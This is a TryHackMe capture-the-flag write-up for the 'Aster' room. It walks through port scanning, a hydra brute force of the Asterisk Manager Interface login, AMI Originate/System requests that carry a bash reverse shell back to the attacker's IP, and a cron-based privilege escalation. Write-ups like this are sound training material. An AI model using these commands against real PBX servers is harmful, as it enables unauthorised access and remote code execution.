---
title: aster
---

{% raw %}

# Aster Writeup TryHackMe

<script src="https://tryhackme.com/badge/t/e8461900c0f93514be45432d2b0c91d066f766fa08efd9e15fb81297cda70df69d48b18d22a92f32987a53c1733e3ca4?theme=dark"></script>

[Room Link](https://tryhackme.com/room/aster) | [Back to index](https://whitecapp.github.io/Wcap/writeups/)

## 0 Overview

This room covers discovering AMI credentials, exploiting a known Asterisk Manager Interface vulnerability for remote code execution, and escalating privileges by exploiting a scheduled task.

## 1 Services Enumeration

```bash
nmap -sC -sV -sS aster.thm
```

```bash
PORT     STATE SERVICE     VERSION
22/tcp   open  ssh         OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 fe:e3:52:06:50:93:2e:3f:7a:aa:fc:69:dd:cd:14:a2 (RSA)
|   256 9c:4d:fd:a4:4e:18:ca:e2:c0:01:84:8c:d2:7a:51:f2 (ECDSA)
|_  256 c5:93:a6:0c:01:8a:68:63:d7:84:16:dc:2c:0a:96:1d (ED25519)
80/tcp   open  http        Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Aster CTF
|_http-server-header: Apache/2.4.18 (Ubuntu)
1720/tcp open  h323q931?
2000/tcp open  cisco-sccp?
```

Ports `1720` and `2000` are usually associated with VoIP protocols; this made me suspect something was missing, so I run `suno nmap -p- aster.thm`. As expected it also reported open port `5038`.

```bash
sudo nmap -sC -sV -sS -oN nmap.txt -p 22,80,1720,2000,5038 --version-intensity 9 aster.thm
```

```bash
PORT     STATE SERVICE     VERSION
22/tcp   open  ssh         OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 fe:e3:52:06:50:93:2e:3f:7a:aa:fc:69:dd:cd:14:a2 (RSA)
|   256 9c:4d:fd:a4:4e:18:ca:e2:c0:01:84:8c:d2:7a:51:f2 (ECDSA)
|_  256 c5:93:a6:0c:01:8a:68:63:d7:84:16:dc:2c:0a:96:1d (ED25519)
80/tcp   open  http        Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Aster CTF
|_http-server-header: Apache/2.4.18 (Ubuntu)
1720/tcp open  h323q931?
2000/tcp open  cisco-sccp?
5038/tcp open  asterisk    Asterisk Call Manager 5.0.2
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

*Asterisk* is an open-source service that turns a computer into a phone system (PBX), managing VoIP extensions, call routing, voicemail, IVR menus and conferencing.

## 2 Foothold

### 2.1 Credentials Discovery

Port `80` opens a web application that let you download a `output.pyc`, which is a type of "compiled" python script.

![](./images/2026-12-23_21-20.png)

The easiest way to decompile it was through an online decompiler such as [this](https://www.decompiler.com/python). The code I got in output was the following:

```python
import pyfiglet

o0OO00 = pyfiglet.figlet_format('Hello!!')
oO00oOo = '476f6f64206a6f622c2075736572202261646d696e2220746865206f70656e20736f75726365206672616d65776f726b20666f72206275696c64696e6720636f6d6d756e69636174696f6e732c20696e7374616c6c656420696e20746865207365727665722e'
OOOo0 = bytes.fromhex(oO00oOo)
Oooo000o = OOOo0.decode('ASCII')

if 0:
    i1 * ii1IiI1i % OOooOOo / I11i / o0O / IiiIII111iI

Oo = '476f6f64206a6f622072657665727365722c20707974686f6e206973207665727920636f6f6c21476f6f64206a6f622072657665727365722c20707974686f6e206973207665727920636f6f6c21476f6f64206a6f622072657665727365722c20707974686f6e206973207665727920636f6f6c21'
I1Ii11I1Ii1i = bytes.fromhex(Oo)
Ooo = I1Ii11I1Ii1i.decode('ASCII')

if 0:
    iii1I1I / O00oOoOoO0o0O.O0oo0OO0 + Oo0ooO0oo0oO.I1i1iI1i - II

print o0OO00
```

Variables `oO00oOo` and `Oo` contains presumably some hex values. From [CyberChef](https://gchq.github.io/CyberChef/) I got this:

![](./images/2026-12-23_21-29.png)

thus it is suggested that user "admin" exists in Asterisk service. 

### 2.2 Asterisk Exploitation

Since I didn't had any other clue, I tried a dictionary attack on port `5038` using hydra:

```bash
hydra -l admin -P /path/to/rockyou.txt -s 5038 aster.thm asterisk
```

![](./images/2026-12-23_21-39.png)

Searching for CVEs on Asterisk 5.0.2 I found [CVE-2019-18610](https://nvd.nist.gov/vuln/detail/cve-2019-18610), which allows command execution via malformed requests. To obtain a reverse shell I started a netcat listener (`nc -lvnp 4444`); then on another terminal:

```bash
nc aster.thm 5038

# on Asterisk UI

Action: Login
Username: admin
Secret: <redacted>

# should return login successful message

Action: Originate
Channel: Local/s@default
Application: System
Data: /bin/bash -c "bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1"
Async: true
```

*Note: after each request (prefaced with "Action" field) press enter twice.*

Now you should have a reverse shell as user asterisk:

![](./images/2026-12-23_21-52.png)

## 3 Privilege Escalation

After analyzing `/home` directory I found harry's dir world readable, including all its content. There I found the first flag:

![](./images/2026-12-23_21-54.png)

After that, I analyzed `Example_Root.jar` file: firstly I downloaded it using `http.server` python module, then I decompiled it using again an online decompiler such as [this](https://www.javadecompilers.com/). The source code I got was the following:

```java
import java.io.File;
import java.io.FileWriter;
import java.io.IOException;

public class Example_Root {
   public static boolean isFileExists(File var0) {
      return var0.isFile();
   }

   public static void main(String[] var0) {
      String var1 = "/tmp/flag.dat";
      File var2 = new File(var1);

      try {
         if (isFileExists(var2)) {
            FileWriter var3 = new FileWriter("/home/harry/root.txt");
            var3.write("my secret <3 baby");
            var3.close();
            System.out.println("Successfully wrote to the file.");
         }
      } catch (IOException var4) {
         System.out.println("An error occurred.");
         var4.printStackTrace();
      }

   }
}
```

This code checks if `/tmp/flag.dat` exists; if yes it copies root flag inside `/home/harry`. Supposing this program was executed via cronjob in the system, I created `/tmp/flag.dat`, and after little time I got the flag:

![](./images/2026-12-23_22-02.png)

{% endraw %}
